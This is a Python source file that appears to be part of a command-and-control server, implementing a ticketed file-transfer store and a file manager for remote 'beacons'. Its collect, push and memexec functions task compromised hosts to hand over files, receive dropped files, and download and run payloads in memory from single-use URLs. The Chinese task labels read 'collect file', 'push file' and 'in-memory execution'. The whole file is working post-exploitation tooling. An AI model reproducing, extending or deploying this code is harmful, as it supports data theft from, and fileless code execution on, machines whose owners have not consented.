from __future__ import annotations

import hashlib
import ipaddress
import json
import os
import re
import secrets
import threading
import time
import zlib
from contextlib import contextmanager
from pathlib import Path

try:
    import fcntl
except ImportError:  # pragma: no cover
    fcntl = None
    import msvcrt
from urllib.parse import quote

from cryptography.fernet import Fernet, InvalidToken

from .file_store import new_id, now_iso

DEFAULT_MAX_BYTES = 2 * 1024 * 1024 * 1024
DEFAULT_TTL_SECONDS = 3600
DEFAULT_DOWNLOAD_TTL_SECONDS = 900


class FileTransferStore:
    """Shared artifact/ticket store used by the control plane and 61325."""

    ARTIFACT_ID_RE = re.compile(r"^file_[0-9a-f]{32}$")

    def __init__(self, runtime_dir: Path | str):
        self.root = Path(runtime_dir) / "file_manager"
        self.blobs_dir = self.root / "blobs"
        self.legacy_files_dir = self.root / "files"
        self.artifacts_dir = self.root / "artifacts"
        self.tickets_dir = self.root / "tickets"
        self.tmp_dir = self.root / "tmp"
        for directory in (self.root, self.blobs_dir, self.artifacts_dir, self.tickets_dir, self.tmp_dir):
            directory.mkdir(parents=True, exist_ok=True)
            try:
                directory.chmod(0o700)
            except OSError:
                pass
        self.settings_path = self.root / "settings.json"
        self.token_key_path = self.root / "token.key"
        self._ticket_lock = threading.RLock()
        self.ticket_lock_file = self.tickets_dir / ".ticket.lock"
        self._migrate_artifacts()

    def _write_json(self, path: Path, value: dict) -> None:
        path.parent.mkdir(parents=True, exist_ok=True)
        tmp = path.with_suffix(path.suffix + ".tmp")
        tmp.write_text(json.dumps(value, ensure_ascii=False, indent=2), encoding="utf-8")
        try:
            tmp.chmod(0o600)
        except OSError:
            pass
        tmp.replace(path)

    def _read_json(self, path: Path, default=None):
        try:
            return json.loads(path.read_text(encoding="utf-8"))
        except Exception:
            return default

    @contextmanager
    def _ticket_file_lock(self):
        with self._ticket_lock:
            self.ticket_lock_file.parent.mkdir(parents=True, exist_ok=True)
            handle = self.ticket_lock_file.open("a+b")
            try:
                os.chmod(self.ticket_lock_file, 0o600)
            except OSError:
                pass
            try:
                if fcntl is not None:
                    fcntl.flock(handle.fileno(), fcntl.LOCK_EX)
                else:  # pragma: no cover - Windows fallback
                    handle.seek(0)
                    msvcrt.locking(handle.fileno(), msvcrt.LK_LOCK, 1)
                yield
            finally:
                try:
                    if fcntl is not None:
                        fcntl.flock(handle.fileno(), fcntl.LOCK_UN)
                    else:  # pragma: no cover
                        handle.seek(0)
                        msvcrt.locking(handle.fileno(), msvcrt.LK_UNLCK, 1)
                finally:
                    handle.close()

    def _fernet(self) -> Fernet:
        if not self.token_key_path.exists():
            self.token_key_path.write_bytes(Fernet.generate_key())
        try:
            self.token_key_path.chmod(0o600)
        except OSError:
            pass
        return Fernet(self.token_key_path.read_bytes().strip())

    def _encrypt_token(self, token: str) -> str:
        return self._fernet().encrypt(token.encode("utf-8")).decode("ascii")

    def _decrypt_token(self, value: str) -> str:
        try:
            return self._fernet().decrypt(str(value).encode("ascii")).decode("utf-8")
        except (InvalidToken, ValueError, OSError):
            return ""

    @staticmethod
    def safe_name(name: str) -> str:
        name = str(name or "").replace("\\", "/").split("/")[-1].strip()
        name = "".join(ch for ch in name if ch >= " " and ch not in '<>:"/\\|?*')
        return name[:180] or "upload"

    @classmethod
    def storage_name(cls, name: str) -> str:
        original = cls.safe_name(name)
        return original if original.endswith(".file") else original + ".file"

    @staticmethod
    def random_folder() -> str:
        return secrets.token_hex(5)

    @staticmethod
    def random_token() -> str:
        alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-"
        return "".join(secrets.choice(alphabet) for _ in range(10))

    @staticmethod
    def normalize_allowed_ips(values) -> list[str]:
        if isinstance(values, str):
            values = [item.strip() for item in re.split(r"[,\n]+", values) if item.strip()]
        result = []
        for item in values or []:
            value = str(item).strip()
            if not value:
                continue
            if value == "*":
                result.append(value)
                continue
            try:
                result.append(str(ipaddress.ip_network(value, strict=False)))
            except ValueError as exc:
                raise ValueError(f"invalid allowed IP/CIDR: {value}") from exc
        return list(dict.fromkeys(result))

    def get_settings(self) -> dict:
        settings = self._read_json(self.settings_path, {}) or {}
        defaults = {
            "settings_version": 2,
            "ip_allowlist": ["0.0.0.0/0"],
            "allow_browser_upload": True,
            "payload_download_ip_restricted": True,
        }
        if int(settings.get("settings_version", 0)) != 2:
            settings = dict(defaults)
            self._write_json(self.settings_path, settings)
            return settings
        return {**defaults, **{key: settings[key] for key in defaults if key in settings}}

    def set_settings(self, values: dict) -> dict:
        settings = self.get_settings()
        settings["settings_version"] = 2
        if "ip_allowlist" in values:
            settings["ip_allowlist"] = self.normalize_allowed_ips(values.get("ip_allowlist") or [])
        if "allow_browser_upload" in values:
            settings["allow_browser_upload"] = bool(values["allow_browser_upload"])
        if "payload_download_ip_restricted" in values:
            settings["payload_download_ip_restricted"] = bool(values["payload_download_ip_restricted"])
        self._write_json(self.settings_path, settings)
        return settings

    def _ticket_path(self, token: str) -> Path:
        return self.tickets_dir / (hashlib.sha256(str(token).encode("utf-8")).hexdigest() + ".json")

    @staticmethod
    def _normalize_direction(direction: str) -> str:
        direction = str(direction or "")
        if direction in {"upload", "to_server"}:
            return "upload"
        if direction in {"download", "to_target"}:
            return "download"
        raise ValueError("invalid ticket direction")

    def create_ticket(self, *, direction: str, beacon_id: str = "", source_ip: str = "",
                      max_bytes: int | None = None, allowed_ips=None,
                      ttl_seconds: int | None = None, max_uses: int | None = None) -> dict:
        direction = self._normalize_direction(direction)
        settings = self.get_settings()
        token = self.random_token()
        ticket_id = new_id("ft_")
        allowed = self.normalize_allowed_ips(allowed_ips or [])
        if not allowed:
            allowed = self.normalize_allowed_ips(settings.get("ip_allowlist") or [])
        if not allowed and source_ip:
            allowed = [source_ip]
        try:
            max_uses_value = int(max_uses if max_uses is not None else 1)
        except (TypeError, ValueError):
            max_uses_value = 1
        max_uses_value = max(0, max_uses_value)
        default_ttl = DEFAULT_DOWNLOAD_TTL_SECONDS if direction == "download" else DEFAULT_TTL_SECONDS
        try:
            ttl_value = int(ttl_seconds) if ttl_seconds is not None else default_ttl
        except (TypeError, ValueError):
            ttl_value = default_ttl
        expires_at = 0 if ttl_value <= 0 else time.time() + max(30, ttl_value)
        record = {
            "id": ticket_id,
            "token_hash": hashlib.sha256(token.encode("utf-8")).hexdigest(),
            "token_ciphertext": self._encrypt_token(token),
            "direction": direction,
            "scope": "directory" if direction == "download" else "upload_ticket",
            "beacon_id": beacon_id,
            "source_ip": source_ip,
            "allowed_ips": allowed,
            "max_bytes": max(1, int(max_bytes or DEFAULT_MAX_BYTES)),
            "created_at": now_iso(),
            "expires_at": expires_at,
            "max_uses": max_uses_value,
            "used_count": 0,
            "used": False,
            "last_used_at": None,
        }
        self._write_json(self._ticket_path(token), record)
        url_path = self.url_path_for_record(record)
        return {**self.public_ticket(record), "ticket_id": ticket_id, "token": token, "url_path": url_path}

    def public_ticket(self, record: dict) -> dict:
        row = {key: value for key, value in record.items() if key not in {"token_hash", "token_ciphertext"}}
        used_count = int(record.get("used_count", 1 if record.get("used") else 0) or 0)
        now_ts = time.time()
        reserved_count = len([
            value for value in (record.get("reservations") or {}).values()
            if isinstance(value, (int, float)) and now_ts - value <= 600
        ])
        max_uses = int(record.get("max_uses", 1) if record.get("max_uses") is not None else 1)
        row["used_count"] = used_count
        row["reserved_count"] = reserved_count
        row["max_uses"] = max_uses
        row["remaining_uses"] = None if max_uses == 0 else max(0, max_uses - used_count - reserved_count)
        row["invalid"] = not self.ticket_valid(record)
        return row

    def url_path_for_record(self, record: dict) -> str:
        token = self._decrypt_token(str(record.get("token_ciphertext", "")))
        if record.get("direction") == "upload":
            return f"/u/{token}/"
        return f"/d/{token}/"

    def find_ticket(self, token: str) -> dict | None:
        if not token or len(token) > 256:
            return None
        return self._read_json(self._ticket_path(token), None)

    @staticmethod
    def ticket_valid(ticket: dict | None, direction: str | None = None) -> bool:
        if not isinstance(ticket, dict):
            return False
        if direction and ticket.get("direction") != direction:
            return False
        used_count = int(ticket.get("used_count", 1 if ticket.get("used") else 0) or 0)
        now_ts = time.time()
        reservations = {
            key: value for key, value in (ticket.get("reservations") or {}).items()
            if isinstance(value, (int, float)) and now_ts - value <= 600
        }
        reserved_count = len(reservations)
        max_uses = int(ticket.get("max_uses", 1) if ticket.get("max_uses") is not None else 1)
        if max_uses > 0 and used_count + reserved_count >= max_uses:
            return False
        try:
            expires_at = float(ticket.get("expires_at", 0) or 0)
            if expires_at > 0 and expires_at < time.time():
                return False
        except (TypeError, ValueError):
            return False
        return True

    @staticmethod
    def ip_in_list(client_ip: str, values) -> bool:
        values = list(values or [])
        if "*" in values:
            return True
        try:
            address = ipaddress.ip_address(str(client_ip))
        except ValueError:
            return False
        for item in values:
            try:
                network = ipaddress.ip_network(str(item), strict=False)
                if address.version == network.version and address in network:
                    return True
            except ValueError:
                continue
        return False

    def ip_allowed(self, ticket: dict, client_ip: str) -> bool:
        return self.ip_in_list(client_ip, ticket.get("allowed_ips") or [])

    def reserve_ticket(self, token: str) -> tuple[dict, str] | None:
        with self._ticket_file_lock():
            path = self._ticket_path(token)
            record = self._read_json(path, None)
            if not record or not self.ticket_valid(record):
                return None
            reservation_id = secrets.token_hex(12)
            now_ts = time.time()
            reservations = {
                key: value for key, value in (record.get("reservations") or {}).items()
                if isinstance(value, (int, float)) and now_ts - value <= 600
            }
            reservations[reservation_id] = now_ts
            record["reservations"] = reservations
            self._write_json(path, record)
            return record, reservation_id

    def commit_ticket(self, token: str, reservation_id: str) -> dict | None:
        with self._ticket_file_lock():
            path = self._ticket_path(token)
            record = self._read_json(path, None)
            if not record:
                return None
            reservations = dict(record.get("reservations") or {})
            if reservation_id not in reservations:
                return None
            reservations.pop(reservation_id, None)
            record["reservations"] = reservations
            used_count = int(record.get("used_count", 1 if record.get("used") else 0) or 0) + 1
            max_uses = int(record.get("max_uses", 1) if record.get("max_uses") is not None else 1)
            record["used_count"] = used_count
            record["used"] = bool(max_uses > 0 and used_count >= max_uses)
            record["last_used_at"] = now_iso()
            self._write_json(path, record)
            return record

    def release_ticket(self, token: str, reservation_id: str) -> dict | None:
        with self._ticket_file_lock():
            path = self._ticket_path(token)
            record = self._read_json(path, None)
            if not record:
                return None
            reservations = dict(record.get("reservations") or {})
            if reservation_id not in reservations:
                return record
            reservations.pop(reservation_id, None)
            record["reservations"] = reservations
            self._write_json(path, record)
            return record

    def consume_ticket(self, token: str) -> dict | None:
        reserved = self.reserve_ticket(token)
        if not reserved:
            return None
        _, reservation_id = reserved
        return self.commit_ticket(token, reservation_id)

    def mark_ticket(self, token: str, **updates) -> dict | None:
        path = self._ticket_path(token)
        record = self._read_json(path, None)
        if not record:
            return None
        record.update(updates)
        self._write_json(path, record)
        return record

    def update_ticket(self, ticket_id: str, values: dict) -> dict | None:
        with self._ticket_file_lock():
            return self._update_ticket_unlocked(ticket_id, values)

    def _update_ticket_unlocked(self, ticket_id: str, values: dict) -> dict | None:
        for path in self.tickets_dir.glob("*.json"):
            record = self._read_json(path, None)
            if not record or record.get("id") != ticket_id:
                continue
            if "allowed_ips" in values:
                record["allowed_ips"] = self.normalize_allowed_ips(values.get("allowed_ips") or [])
            if "max_bytes" in values:
                record["max_bytes"] = max(1, int(values["max_bytes"]))
            if "max_uses" in values:
                record["max_uses"] = max(0, int(values["max_uses"]))
            if "ttl_seconds" in values:
                ttl = int(values["ttl_seconds"])
                record["expires_at"] = 0 if ttl <= 0 else time.time() + max(30, ttl)
            used_count = int(record.get("used_count", 1 if record.get("used") else 0) or 0)
            max_uses = int(record.get("max_uses", 1) if record.get("max_uses") is not None else 1)
            record["used"] = bool(max_uses > 0 and used_count >= max_uses)
            self._write_json(path, record)
            return self.public_ticket(record)
        return None

    def prune_reservations(self) -> int:
        removed = 0
        with self._ticket_file_lock():
            now_ts = time.time()
            for path in self.tickets_dir.glob("*.json"):
                record = self._read_json(path, None)
                if not record:
                    continue
                reservations = dict(record.get("reservations") or {})
                kept = {
                    key: value for key, value in reservations.items()
                    if isinstance(value, (int, float)) and now_ts - value <= 600
                }
                if len(kept) != len(reservations):
                    removed += len(reservations) - len(kept)
                    record["reservations"] = kept
                    self._write_json(path, record)
        return removed

    def delete_invalid_tickets(self) -> list[str]:
        deleted = []
        with self._ticket_file_lock():
            now_ts = time.time()
            for path in self.tickets_dir.glob("*.json"):
                record = self._read_json(path, None)
                if not record:
                    continue
                active_reservations = [
                    value for value in (record.get("reservations") or {}).values()
                    if isinstance(value, (int, float)) and now_ts - value <= 600
                ]
                if active_reservations:
                    continue
                if not self.ticket_valid(record):
                    deleted.append(str(record.get("id", "")))
                    path.unlink(missing_ok=True)
        return deleted

    def delete_ticket(self, ticket_id: str) -> bool:
        with self._ticket_file_lock():
            for path in self.tickets_dir.glob("*.json"):
                record = self._read_json(path, None)
                if record and record.get("id") == ticket_id:
                    path.unlink(missing_ok=True)
                    return True
        return False

    def list_tickets(self, include_url: bool = True) -> list[dict]:
        rows = []
        for path in self.tickets_dir.glob("*.json"):
            record = self._read_json(path, None)
            if not record:
                continue
            row = self.public_ticket(record)
            if include_url:
                row["url_path"] = self.url_path_for_record(record)
            rows.append(row)
        rows.sort(key=lambda item: item.get("created_at", ""), reverse=True)
        return rows

    @classmethod
    def valid_artifact_id(cls, artifact_id: str) -> bool:
        return bool(cls.ARTIFACT_ID_RE.fullmatch(str(artifact_id or "")))

    @staticmethod
    def _safe_child(root: Path, *parts: str) -> Path:
        resolved_root = root.resolve()
        candidate = root.joinpath(*parts).resolve()
        if candidate == resolved_root or not candidate.is_relative_to(resolved_root):
            raise ValueError("path escapes storage root")
        return candidate

    def artifact_metadata_path(self, artifact_id: str) -> Path:
        artifact_id = str(artifact_id or "")
        if not self.valid_artifact_id(artifact_id):
            raise ValueError("invalid artifact id")
        return self._safe_child(self.artifacts_dir, f"{artifact_id}.json")

    def artifact_record(self, artifact_id: str) -> dict | None:
        try:
            path = self.artifact_metadata_path(artifact_id)
        except ValueError:
            return None
        return self._read_json(path, None)

    def artifact_by_location(self, folder: str, filename: str) -> dict | None:
        for path in self.artifacts_dir.glob("*.json"):
            record = self._read_json(path, None) or {}
            if record.get("storage_folder") == folder and record.get("storage_filename") == filename:
                return record
        return None

    def artifact_path(self, artifact_id: str) -> Path:
        if not self.valid_artifact_id(str(artifact_id or "")):
            raise ValueError("invalid artifact id")
        record = self.artifact_record(artifact_id) or {}
        folder = str(record.get("storage_folder", ""))
        filename = str(record.get("storage_filename", ""))
        if folder and filename:
            return self._safe_child(self.blobs_dir, folder, filename)
        # Legacy fallback for records not yet migrated.
        return self._safe_child(self.legacy_files_dir, f"{artifact_id}.bin")

    def list_artifacts(self) -> list[dict]:
        rows = []
        for path in self.artifacts_dir.glob("*.json"):
            record = self._read_json(path, None)
            if isinstance(record, dict):
                rows.append(record)
        rows.sort(key=lambda item: item.get("created_at", ""), reverse=True)
        return rows

    def create_artifact_from_temp(self, temp_path: Path, *, name: str, size: int, sha256: str,
                                  source: str, beacon_id: str = "", source_ip: str = "",
                                  original_path: str = "", platform: str = "",
                                  folder: str | None = None, filename: str | None = None,
                                  ephemeral: bool = False) -> dict:
        artifact_id = new_id("file_")
        storage_folder = folder or self.random_folder()
        storage_filename = filename or self.storage_name(name)
        folder_path = self.blobs_dir / storage_folder
        folder_path.mkdir(parents=True, exist_ok=True)
        try:
            folder_path.chmod(0o700)
        except OSError:
            pass
        target = folder_path / storage_filename
        root = self.blobs_dir.resolve()
        if not target.resolve().is_relative_to(root):
            raise ValueError("invalid artifact path")
        os.replace(temp_path, target)
        try:
            target.chmod(0o600)
        except OSError:
            pass
        record = {
            "artifact_id": artifact_id,
            "name": self.safe_name(name),
            "storage_folder": storage_folder,
            "storage_filename": storage_filename,
            "size": int(size),
            "sha256": str(sha256),
            "source": source,
            "beacon_id": beacon_id,
            "source_ip": source_ip,
            "original_path": original_path,
            "platform": platform,
            "created_at": now_iso(),
            "status": "ready",
            "ephemeral": bool(ephemeral),
        }
        self._write_json(self.artifacts_dir / f"{artifact_id}.json", record)
        return record

    def delete_artifact(self, artifact_id: str) -> bool:
        try:
            metadata_path = self.artifact_metadata_path(artifact_id)
            blob_path = self.artifact_path(artifact_id)
        except ValueError:
            return False
        record = self._read_json(metadata_path, None)
        if not record:
            return False
        blob_path.unlink(missing_ok=True)
        metadata_path.unlink(missing_ok=True)
        return True

    def new_temp_path(self, prefix: str = "upload") -> Path:
        return self.tmp_dir / f"{prefix}_{secrets.token_hex(12)}.part"

    def _migrate_artifacts(self) -> None:
        for path in self.artifacts_dir.glob("*.json"):
            record = self._read_json(path, None)
            if not isinstance(record, dict) or record.get("storage_folder"):
                continue
            artifact_id = str(record.get("artifact_id") or path.stem)
            old = self.legacy_files_dir / f"{artifact_id}.bin"
            if not old.exists():
                continue
            folder = self.random_folder()
            filename = self.storage_name(str(record.get("name") or "upload"))
            target = self.blobs_dir / folder
            target.mkdir(parents=True, exist_ok=True)
            os.replace(old, target / filename)
            record["storage_folder"] = folder
            record["storage_filename"] = filename
            self._write_json(path, record)


class FileManager:
    def __init__(self, runtime):
        self.runtime = runtime
        self.store = FileTransferStore(runtime.settings.runtime_dir)

    def settings(self) -> dict:
        return self.store.get_settings()

    def set_settings(self, values: dict) -> dict:
        return self.store.set_settings(values)

    def list_artifacts(self) -> list[dict]:
        return self.store.list_artifacts()

    def show_artifact(self, artifact_id: str) -> dict:
        record = self.store.artifact_record(artifact_id)
        if not record:
            raise ValueError("artifact not found")
        return record

    def delete_artifact(self, artifact_id: str) -> dict:
        if not self.store.delete_artifact(artifact_id):
            raise ValueError("artifact not found")
        return {"deleted": artifact_id}

    def _with_url(self, ticket: dict) -> dict:
        ticket = dict(ticket)
        path = ticket.get("url_path") or self.store.url_path_for_record(ticket)
        ticket["url_path"] = path
        ticket["url"] = f"{self.runtime.data_plane.base_url}{path}"
        return ticket

    def list_tickets(self, include_url: bool = True) -> list[dict]:
        if not include_url:
            return self.store.list_tickets(include_url=False)
        return [self._with_url(item) for item in self.store.list_tickets(include_url=True)]

    def create_ticket(self, args: dict) -> dict:
        direction = self.store._normalize_direction(str(args.get("direction") or "upload"))
        ticket = self.store.create_ticket(
            direction=direction,
            beacon_id=str(args.get("beacon_id") or ""),
            max_bytes=args.get("max_bytes"),
            allowed_ips=args.get("allowed_ips"),
            ttl_seconds=args.get("ttl_seconds"),
            max_uses=args.get("max_uses"),
        )
        return self._with_url(ticket)

    def update_ticket(self, ticket_id: str, args: dict) -> dict:
        updated = self.store.update_ticket(ticket_id, args)
        if not updated:
            raise ValueError("ticket not found")
        url_path = ""
        for row in self.store.list_tickets(include_url=True):
            if str(row.get("id", "")) == str(ticket_id):
                url_path = str(row.get("url_path") or "")
                break
        return self._with_url({**updated, **({"url_path": url_path} if url_path else {})})

    def delete_invalid_tickets(self) -> dict:
        deleted = self.store.delete_invalid_tickets()
        return {"deleted": deleted, "count": len(deleted)}

    def delete_ticket(self, ticket_id: str) -> dict:
        if not self.store.delete_ticket(ticket_id):
            raise ValueError("ticket not found")
        return {"deleted": ticket_id}

    def _public_url(self, url_path: str) -> str:
        return f"{self.runtime.data_plane.base_url}{url_path}"

    def _allowed_ips(self, source_ip: str) -> list[str]:
        settings = self.store.get_settings()
        allowed = list(settings.get("ip_allowlist") or [])
        if not allowed:
            allowed = [source_ip] if source_ip else []
        try:
            from urllib.parse import urlsplit
            host = urlsplit(self.runtime.data_plane.base_url).hostname
            if host in {"127.0.0.1", "localhost", "::1"} and "127.0.0.1" not in allowed:
                allowed.append("127.0.0.1")
        except Exception:
            pass
        return allowed

    def collect(self, args: dict) -> dict:
        beacon_id = str(args.get("beacon_id", ""))
        beacon = self.runtime._require_online_beacon(beacon_id)
        path = str(args.get("path", "")).strip()
        if not path:
            raise ValueError("path is required")
        ticket = self.store.create_ticket(
            direction="upload",
            beacon_id=beacon_id,
            source_ip=str(beacon.get("remote_ip") or ""),
            max_bytes=DEFAULT_MAX_BYTES,
            allowed_ips=args.get("allowed_ips") or self._allowed_ips(str(beacon.get("remote_ip") or "")),
        )
        ticket = self._with_url(ticket)
        task = self.runtime.tasks.create_task(
            beacon_id,
            plugin="download",
            args={
                "url": ticket["url"],
                "path": path,
                "max_bytes": ticket["max_bytes"],
                "ticket_id": ticket["ticket_id"],
            },
            risk="R2",
            display=f"收集文件 {path}",
        )
        return {"task": task, "ticket": ticket, "beacon_id": beacon_id, "path": path}

    def push(self, args: dict) -> dict:
        beacon_id = str(args.get("beacon_id", ""))
        beacon = self.runtime._require_online_beacon(beacon_id)
        artifact_id = str(args.get("artifact_id", ""))
        artifact = self.store.artifact_record(artifact_id)
        if not artifact:
            raise ValueError("artifact not found")
        target_path = str(args.get("path", "")).strip()
        if not target_path:
            raise ValueError("target path is required")
        ticket = self.store.create_ticket(
            direction="download",
            beacon_id=beacon_id,
            source_ip=str(beacon.get("remote_ip") or ""),
            max_bytes=artifact.get("size", 0),
            allowed_ips=args.get("allowed_ips") or self._allowed_ips(str(beacon.get("remote_ip") or "")),
        )
        ticket = self._with_url(ticket)
        concrete_path = f"/d/{ticket['token']}/{quote(str(artifact.get('storage_folder') or ''), safe='')}/{quote(str(artifact.get('storage_filename') or ''), safe='')}"
        concrete_url = self._public_url(concrete_path)
        ticket["download_url"] = concrete_url
        task = self.runtime.tasks.create_task(
            beacon_id,
            plugin="upload",
            args={
                "url": concrete_url,
                "path": target_path,
                "expected_sha256": artifact.get("sha256", ""),
                "max_bytes": artifact.get("size", 0),
                "ticket_id": ticket["ticket_id"],
            },
            risk="R2",
            display=f"下发文件 {target_path}",
        )
        return {"task": task, "ticket": ticket, "beacon_id": beacon_id, "artifact_id": artifact_id, "path": target_path}
    def memexec(self, args: dict) -> dict:
        beacon_id = str(args.get("beacon_id", ""))
        beacon = self.runtime._require_online_beacon(beacon_id)
        artifact_id = str(args.get("artifact_id", ""))
        artifact = self.store.artifact_record(artifact_id)
        if not artifact:
            raise ValueError("artifact not found")
        source_path = self.store.artifact_path(artifact_id)
        if not source_path.is_file():
            raise ValueError("artifact file not found")
        raw_compress = args.get("compress", True)
        if isinstance(raw_compress, bool):
            compress = raw_compress
        else:
            compress = str(raw_compress).strip().lower() not in {"0", "false", "no", "off", ""}
        delivery_artifact = artifact
        compression = ""
        if compress:
            raw = source_path.read_bytes()
            packed = zlib.compress(raw, 6)
            if len(packed) < len(raw):
                temp = self.store.new_temp_path("memexec")
                temp.write_bytes(packed)
                delivery_artifact = self.store.create_artifact_from_temp(
                    temp,
                    name=f"{artifact.get('name', 'program')}.z",
                    size=len(packed),
                    sha256=hashlib.sha256(packed).hexdigest(),
                    source="memexec",
                    beacon_id=beacon_id,
                    original_path=str(artifact.get("name") or ""),
                    platform=str(beacon.get("platform") or ""),
                    ephemeral=True,
                )
                compression = "zlib"
        try:
            timeout_value = float(args.get("timeout", 60))
        except (TypeError, ValueError) as exc:
            raise ValueError("timeout must be a number") from exc
        if timeout_value < 0:
            raise ValueError("timeout must be >= 0")
        timeout = None if timeout_value == 0 else max(0.5, min(timeout_value, 86400.0))
        delivery_size = int(delivery_artifact.get("size", 0) or 0)
        original_size = int(artifact.get("size", 0) or 0)
        ticket = self.store.create_ticket(
            direction="download",
            beacon_id=beacon_id,
            source_ip=str(beacon.get("remote_ip") or ""),
            max_bytes=max(delivery_size, 1),
            allowed_ips=args.get("allowed_ips") or self._allowed_ips(str(beacon.get("remote_ip") or "")),
            ttl_seconds=int(args.get("ttl_seconds", 300) or 300),
            max_uses=1,
        )
        ticket = self._with_url(ticket)
        concrete_path = f"/d/{ticket['token']}/{quote(str(delivery_artifact.get('storage_folder') or ''), safe='')}/{quote(str(delivery_artifact.get('storage_filename') or ''), safe='')}"
        concrete_url = self._public_url(concrete_path)
        ticket["download_url"] = concrete_url
        memexec_args = {
            "url": concrete_url,
            "mode": "url",
            "compression": compression,
            "max_bytes": max(original_size, delivery_size, 1),
            "timeout": timeout,
            "expected_sha256": str(delivery_artifact.get("sha256") or ""),
        }
        raw_argv = args.get("argv") if args.get("argv") is not None else args.get("exec_args")
        if raw_argv not in (None, ""):
            memexec_args["argv"] = raw_argv
        if str(args.get("argv0") or "").strip():
            memexec_args["argv0"] = str(args.get("argv0")).strip()
        task = self.runtime.tasks.create_task(
            beacon_id,
            plugin="memexec",
            args=memexec_args,
            risk="R3",
            display=f"内存执行 {artifact.get('name', 'program')}",
        )
        return {
            "task": task,
            "ticket": ticket,
            "beacon_id": beacon_id,
            "artifact_id": artifact_id,
            "delivery_artifact_id": delivery_artifact.get("artifact_id"),
            "compressed": bool(compression),
            "compression": compression,
            "download_url": concrete_url,
            "mode": "server",
        }

